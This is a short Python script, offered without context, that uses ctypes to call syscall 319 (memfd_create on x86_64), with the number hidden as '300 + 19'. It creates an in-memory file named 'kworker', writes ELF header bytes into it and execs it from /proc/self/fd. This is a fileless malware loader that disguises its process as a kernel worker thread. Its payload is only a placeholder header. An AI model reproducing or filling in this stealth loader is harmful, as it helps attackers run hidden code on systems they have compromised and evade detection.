import ctypes, os
libc = ctypes.CDLL(None)
nr = 300 + 19
fd = libc.syscall(nr, b'kworker', 1)
os.write(fd, b'\x7fELF')
os.execve(f'/proc/self/fd/{fd}', ['kworker'], os.environ)
